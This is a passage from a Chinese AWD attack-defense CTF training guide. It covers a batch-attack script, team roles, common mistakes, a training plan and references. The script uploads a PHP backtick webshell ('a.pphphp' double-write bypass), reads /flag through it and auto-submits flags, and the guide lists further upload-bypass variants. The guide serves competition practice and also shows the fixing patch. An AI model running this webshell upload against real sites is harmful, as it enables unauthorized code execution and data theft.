log = logging.getLogger('awd')

submitted = set()

def submit_flag(flag):
    if flag in submitted:
        return
    submitted.add(flag)
    try:
        r = requests.post(SUBMIT_URL, data={'flag': flag, 'token': TOKEN}, timeout=5)
        log.info('提交 %s -> %s %s', flag, r.status_code, r.text[:60])
        if r.status_code != 200:
            submitted.discard(flag)      # 提交失败要回填，否则这个 flag 永久丢失
    except Exception as e:
        submitted.discard(flag)
        log.warning('提交失败 %s %s', flag, e)

def attack(ip):
    try:
        url = 'http://%s/upload.php' % ip
        requests.post(url,
                      files={'file': ('a.pphphp', b'<?=`$_GET[0]`;?>', 'image/jpeg')},
                      timeout=3)
        r = requests.get('http://%s/uploads/a.php?0=/bin/cat%%20/flag' % ip, timeout=3)
        for f in re.findall(r'flag\{[^}]+\}', r.text):
            submit_flag(f)
    except Exception as e:
        log.debug('打失败 %s %s', ip, e)

def main():
    while True:
        with ThreadPoolExecutor(max_workers=WORKERS) as pool:
            pool.map(attack, TARGETS)
        time.sleep(INTERVAL)

if __name__ == '__main__':
    main()
```

### 7.2 四条纪律

| 纪律 | 说明 |
| --- | --- |
| 配置化 | IP、端口、路径读配置，不硬编码 |
| 超时 | 每个请求 `timeout=3`，否则一队挂了全脚本卡死 |
| 去重 | flag 存 `set`；提交失败要 discard 回填 |
| 留痕 | 用 `logging` 落盘，不用 `print` |

### 7.3 五个坑

| 坑 | 现象 | 解决 |
| --- | --- | --- |
| `%20` 写成 `%20` | `%` 格式化报错或 URL 被切开 | 写成 `%%20` |
| 正则太宽 | 抓到页面里的示例 flag | 限定 `flag{[a-f0-9]{32}}` 之类 |
| 线程数 50+ | 把靶机打挂，少一个可偷的队 | 10~20 足够 |
| token 过期没发现 | 一直提交失败还以为打不通 | 每次提交都打日志 |
| 只提交不记录 | 复盘时不知道哪条链有效 | 日志里带 IP + payload 摘要 |

### 7.4 不同赛制的提交接口适配

多数赛制是 POST 表单，字段名各异。写一个适配层，换赛制只改一处：

```
def build_payload(flag, token, style):
    if style == 'form':          # 最常见
        return {'flag': flag, 'token': token}
    if style == 'json':
        return {'flag': flag, 'token': token}
    if style == 'multi':         # 一次多 flag
        return {'flags': flag, 'token': token}
    raise ValueError('unknown style')

def submit(flag, style='form'):
    headers = {'Content-Type': 'application/json'} if style == 'json' else {}
    data = build_payload(flag, TOKEN, style)
    return requests.post(SUBMIT_URL, json=data if style == 'json' else data,
                         headers=headers, timeout=5)
```

## 八、实战复盘：Pm-AvatarUpload（安徽省赛）

| 环节 | 做法 | 判断依据 |
| --- | --- | --- |
| 入口 | 头像上传点 | AWD 里几乎所有站都有上传，最高频 |
| 过滤判断 | 传 `a.pphphp` 试验 | 落盘名变 `a.php` → 单次 `str_replace` |
| 绕过 | 双写 | 单次替换不递归 |
| 载荷 | 短一句话木马（反引号执行，参数 `0`） | 体积小、无敏感词 |
| 利用 | 直接 `?0=/bin/cat /flag` | 不上蚁剑，省时间 |
| 得分 | 提交 | — |

如果对手这样防，这条链就废了：

```
$allow = ['jpg', 'png', 'gif'];
$ext = strtolower(pathinfo($_FILES['file']['name'], PATHINFO_EXTENSION));
if (!in_array($ext, $allow, true)) { exit('bad ext'); }
$new = bin2hex(random_bytes(8)) . '.' . $ext;
move_uploaded_file($_FILES['file']['tmp_name'], '/var/www/html/uploads/' . $new);
```

再叠 `chmod -x uploads`，彻底不成立。
三个变体：Content-Type 绕过 / `.htaccess` AddType / `.user.ini` + 图片马。

## 九、分工与沟通
### 9.1 分工剧本（3~5 人）

| 角色 | 开局做什么 | 15 分钟后 | 出问题找谁 |
| --- | --- | --- | --- |
| 防守位 | 备份、改口令、上监控 | 每 5 分钟自检 + 清马 | — |
| 攻击位 | 读源码找 sink | 打通一条链 | 防守位 |
| 工程位 | 写提交脚本 | 封装批量、接进攻击位的 payload | 攻击位 |
| 指挥 | 定优先级、看计分板 | 决定"继续挖"还是"先修" | — |

### 9.2 沟通话术（少说废话，只报状态）

| 场景 | 这么说 |
| --- | --- |
| 发现漏洞 | 「X.X.X.X 上传点，双写绕过，已打通一台」 |
| 被打了 | 「我的 .config.php 被清，进程 PID 已杀，正在观察」 |
| 要改代码 | 「我要改 upload.php 加白名单，2 分钟内 check 可能抖，别慌」 |
| 分数掉了 | 「防御分掉了 1 轮，查一下首页和登录页」 |

## 十、失分黑名单（赛前念一遍）

| 坑 | 后果 | 正确做法 |
| --- | --- | --- |
| `rm -rf` 删漏洞文件 | 路由 404，check 连挂 | 改代码堵洞 |
| WAF 正则太严 | 业务被拦，判宕机 | 白名单强转，跑模拟器 |
| 只攻不防 | 总分负数 | 固定 1 人防守 |
| 手动交 flag | 手速输给脚本 | 赛前写好自动提交 |
| 脚本硬编码 IP | 换题就废 | 读配置 |
| 没设超时 | 一队挂全脚本卡死 | `timeout=3` |
| 不去重 | 重复提交判违规 | `set` 去重 |
| 不备份就改代码 | 无法回滚 | 第 1 分钟 `tar` |
| 清马先删文件 | 5 毫秒后长回来 | 先 `kill` 再删 |
| 打崩对方服务 | 算恶意且少一队可偷 | 先小范围试 |
| 只盯 `.php` | `.phtml`/`.phar` 漏掉 | 后缀列全 |
| 忘查 `.user.ini` | 全局挂马，删了没用 | 查 `auto_prepend_file` |
| 多人同时改代码 | 互相覆盖 | 只留一个人有写权限 |

## 十一、四周训练计划

| 周 | 目标 | 具体动作 | 验收标准 |
| --- | --- | --- | --- |
| 第 1 周 | 环境 + 守得住 | 装 Docker、起 AWDDocker、跑 `watch.py`、传马被自动删、清一次不死马 | 能手写一遍完整开局流程，不看笔记 |
| 第 2 周 | 打得进去 | 用 ctf2awd 改造 2 道做过的题，完整走「源码 → sink → payload → 读 flag」 | 能在 30 分钟内从陌生源码读到 flag |
| 第 3 周 | 能批量 | 起 4 台靶机，用脚本骨架并发打 + 自动提交 | 脚本跑 10 轮不掉、不重复提交 |
| 第 4 周 | 打一场完整的 | 自己组一局 4 队 30 分钟，全流程跑一遍 | 结束时服务零宕机 + 至少偷到一队的 flag |

## 十二、参考资料

| 来源 | 用途 |
| --- | --- |
| `AabyssZG/AWD-Guide`（583★） | 最系统的中文 AWD 手册 |
| `admintony/Prepare-for-AWD`（1080★） | 经典脚本集合 |
| `DasSecurity-HatLab/AoiAWD`（1111★） | 行为监控与溯源 |
| `zhl2008/awd-platform`（644★） | checker 逻辑（当资料读） |
| `Cl0udG0d/AWDDocker`（47★） | 能跑起来的环境 |
| `ProbiusOfficial/ctf2awd`（83★） | 把做题改成攻防题 |
| `zhanglinglingc/lingops`（67★） | 一站式管理 |
| 语雀 CSSEC《AWD 入门 Part1 基础》 | 系统讲义 |
| CTFHub 竞赛模式文档 | 规则与计分逻辑 |

仓库 star 与提交时间为 2026-10-17 实测。工具会失效，用前先确认地址可访问。
{% endraw %}
